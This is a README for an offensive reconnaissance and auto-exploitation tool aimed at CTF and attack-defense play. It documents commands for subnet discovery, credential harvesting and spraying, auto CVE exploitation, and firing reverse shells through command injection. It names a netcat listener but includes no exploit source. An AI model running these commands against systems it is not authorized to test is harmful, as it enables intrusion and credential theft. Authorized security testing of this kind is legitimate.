# reconx

**Recon → triage → loot → farm-export** for authorized CTF targets, in one command.

reconx scans a host, fingerprints its services, confirms web vulnerabilities with
real evidence, auto-loots the easy wins, suggests the exact tools and commands for
everything else, and exports ready-to-run exploits for an Attack-Defense farm — all
with **zero external AI**, pure Python standard library (plus `smbclient` and your
usual pentest tools for the manual steps).

> For use only on systems you are authorized to test (your lab, your THM/HTB boxes,
> a CTF you are entered in).

---

## Features

| | |
|---|---|
| **Port scan + fingerprint** | Top ~114 ports, service banners, HTTP detection, VPN-friendly (tunable workers/timeout) |
| **Web vuln probe** | Crawls the app, confirms **SQLi / LFI / command-injection** on real parameters with evidence (SQL errors, `/etc/passwd`, `uid=`) |
| **Auto-loot** | Grabs the flag on easy wins: anonymous **FTP**, null-session **SMB**, confirmed **LFI/RCE** — skips binaries, no false positives |
| **Playbook (`--steps`)** | Per-port tools + ready commands, **banner-aware CVE detection** (vsftpd 2.3.4, Samba usermap, ProFTPd mod_copy, OpenSSH user-enum, Apache 2.4.49, …) |
| **Advisor (`advise`)** | Type a service/vuln and get a full methodology — the deterministic "ask the tool" brain |
| **Decision engine (`--auto`)** | Runs the real enum tools, **harvests credentials** from files/output, **tries them across services** and confirms what works, then **ranks findings** by exploitability |
| **Interactive mode (`shell`)** | A REPL: ask topics or `scan <ip>` on the fly |
| **Multi-target** | Attack a list of hosts from the CLI or a file |
| **Farm export** | Turns a confirmed web vuln into an AegisFarm exploit file |
| **Payload generator (`payload`)** | Reverse shells with your IP/port filled, plus URL-encoded + base64 variants |
| **Markdown report (`--report`)** | Saves the whole run as clean notes |
| **Web dir-brute** | `--auto` runs gobuster on HTTP ports and surfaces hidden paths |
| **Colour output** | Flags, CVEs and headers stand out; auto-disabled when piped |

---

## Install

```bash
git clone https://github.com/Redha-Saleh/reconx-kit.git
# optional (for SMB loot/steps):
sudo apt install -y smbclient
```
No Python dependencies — standard library only.

## Usage

```bash
python3 reconx-kit/run.py <target> [flags]
```

```bash
# full recon on one host
python3 run.py 10.10.10.5 --steps --loot

# quick sweep (fast scan, skips the retry pass)
python3 run.py 10.10.10.5 --fast

# decision engine: run tools, harvest+correlate creds, rank findings
python3 run.py 10.10.10.5 --auto

# interactive mode
python3 run.py shell

# generate a reverse shell (your ip + port)
python3 run.py payload bash 10.8.1.5 4444
python3 run.py payload all 10.8.1.5 4444

# save a markdown report
python3 run.py 10.10.10.5 --auto --steps --report loot.md

# export a confirmed web vuln as a farm exploit
python3 run.py 10.10.10.5 --loot --export /path/to/farm/exploits

# attack several hosts
python3 run.py 10.0.0.1,10.0.0.2 --loot --steps
python3 run.py --targets hosts.txt --loot

# ask the advisor
python3 run.py advise smb
python3 run.py advise lfi
python3 run.py advise vsftpd
```

### Flags
| flag | does |
|---|---|
| `--steps` | per-port tools + commands + CVE detection |
| `--loot` | auto-grab the flag on easy wins |
| `--auto` | decision engine: run tools, harvest+correlate creds, rank findings |
| `--export [DIR]` | write confirmed web vulns as farm exploits |
| `--report FILE` | write a Markdown report of the run |
| `--targets FILE` | one target per line |
| `--fast` | quick sweep: shorter timeout, skip the retry pass |
| `--shell LHOST:LPORT` | fire a reverse shell through confirmed command-injection |
| `--submit "CMD"` | pipe captured flags to a submitter command |
| `--no-memory` | don't read/write per-host memory |
| `--timeout N` / `--workers N` | tune for slow VPNs (`--workers` = scan concurrency) |
| `--ports 1-2000` | custom port range |

---

## Project layout

```
reconx-kit/
├── run.py              launcher (run from anywhere)
└── reconx/
    ├── config.py       all tunables: ports, probes, flag paths
    ├── scanner.py      port scan + fingerprint
    ├── web.py          crawl + confirm web vulns
    ├── loot.py         auto-grab flag: FTP / SMB / web
    ├── playbook.py     per-port tools + CVE detection
    ├── advisor.py      deterministic methodology advisor (+ GTFOBins, revshells)
    ├── engine.py       decision engine: auto-enum + cred correlation + scoring
    ├── credstore.py    harvests & remembers credentials across services
    ├── repl.py         interactive shell
    ├── farm_export.py  bridge to AegisFarm
    ├── net.py / ui.py  http helper / colours
    └── cli.py          the pipeline
```

Everything tunable lives in `reconx/config.py` and `reconx/playbook.py` — add a
port, a probe, a CVE or a command without touching the logic.

---

## v2 (current)

- ✅ Decision engine (`--auto`): runs real tools and parses them
- ✅ Credential correlation: harvest creds, try them across services, confirm what works
- ✅ Exploitability scoring (ranked findings)
- ✅ Interactive REPL (`shell`)
- ✅ Larger offline knowledge base (GTFOBins, reverse shells, shell upgrade, more CVEs)

## v3

- ✅ Reverse-shell / payload generator (`payload`) with URL + base64 variants
- ✅ Markdown report export (`--report`)
- ✅ Web directory brute-force in `--auto` (gobuster)

## v3.1 — performance (current)

- ⚡ **Async port scanner** — hundreds of concurrent connects (asyncio, not threads).
  A typical top-port scan drops from ~80s to ~5-9s.
- ⚡ **Parallel fingerprinting** — all open ports banner-grabbed at once, not one by one.
- ⚡ **Smart two-pass scan** — fast pass-1 at high concurrency, then a gentle
  low-concurrency retry *only on misses* to catch SYNs dropped over a laggy VPN.
- ⚡ `--fast` quick-sweep flag (shorter timeout, skips the retry pass).
- ⚡ Bounded `nmap` version scan (`--max-retries 1 --host-timeout 60s`) so one slow
  service can't stall `--auto`.

## v3.2 (current)

- 🚀 **Parallel `--auto`** — nmap, gobuster, enum4linux and FTP harvest run
  concurrently instead of one after another (thread-safe credential store).
- 🧠 **Per-host memory** — every run is saved to `~/.reconx/<host>.json`; a re-run
  shows a one-line recall of what was found before (`--no-memory` to disable).
- 💥 **More web detection** — reflected **XSS** and **SSTI** (`{{7*7}}`) added to the
  probe, alongside SQLi / LFI / command-injection.
- 🐚 **Auto reverse-shell** — `--shell LHOST:LPORT` fires a reverse shell through a
  confirmed command-injection (start `nc -lvnp` first).
- 🚩 **Flag capture + submit** — all flags found are collected, saved to
  `flags_<host>.txt`, and (with `--submit "CMD"`) piped to your farm submitter.

```bash
# attack-defense: scan, loot, auto-exploit, submit flags to the farm
python3 run.py 10.0.0.5 --auto --loot --shell 10.8.1.5:4444 --submit "python3 submitter.py"
```

## v3.3 (current)

- ⚡ **Parallel multi-target** — scan many hosts at once with clean per-host output
  (`--parallel N`, auto by default).
- 🌐 **Wider enumeration** — SNMP (`snmpwalk`), NFS (`showmount`), and
  unauthenticated **Redis** (pure-stdlib socket) folded into `--auto`.
- 🔑 **Default-credential spray** — classic weak logins (admin/admin, root/toor…)
  tried on FTP automatically.
- 🧠 **Smarter `➤ NEXT`** — every run ends with the single highest-value next move
  and the exact command to run it (RCE → shell, SQLi → sqlmap, creds → login…).
- 🙂 **Friendlier** — ASCII banner, per-run timing, and a one-line TL;DR summary.

## v4.0 (current) — attack-defense & auto-exploit

- 🔁 **Loop mode** `--loop 60` — re-attack + re-submit flags every N seconds
  (built for attack-defense rounds).
- 🛰️ **Subnet discovery** `--discover 10.0.0.0/24` — find live hosts fast, then attack them.
- 💣 **Auto CVE exploits** `--exploit` — vsftpd 2.3.4 backdoor (pure stdlib),
  Samba usermap, **plus LFI→source-disclosure** via `php://filter`.
- 🎯 **One-shot pwn** `--pwn YOUR_IP` = `--auto --loot --steps --exploit --shell YOUR_IP:4444 --report`.
- 📦 **Offline knowledge base** `kb [dir]` — dumps every advisor guide + payload
  cheatsheet + a bundled 194-word dir wordlist (gobuster falls back to it, no internet needed).
- 📄 **HTML report** `--html run.html` — styled, shareable.
- 🌐 **Wider web checks** — `.git`, `.env`, backups, `phpinfo`, `server-status`, and more.

```bash
# attack-defense: discover the subnet, pwn every host, resubmit each round
python3 run.py --discover 10.0.0.0/24 --pwn 10.8.1.5 --submit "python3 submitter.py" --loop 60

# one host, full send
python3 run.py 10.10.10.5 --pwn 10.8.1.5 --html loot.html

# bake the offline cheat-sheet before the match
python3 run.py kb ./ctf-notes
```

## v4.1

- 📚 **Advisor is now a 63-topic offline encyclopedia** — every service, web vuln,
  CMS, post-exploitation and Active-Directory technique, with ready-to-run commands.
  `advise list` shows them all; port numbers resolve too (`advise 5985` → WinRM).

## Roadmap (v5)

- Parse LDAP / RPC output into the credstore
- Default-credential spraying for web logins
- Live multi-host TUI dashboard

---

## License

MIT — see [LICENSE](LICENSE).

## Disclaimer

For educational use and authorized testing only. You are responsible for how you
use this tool.
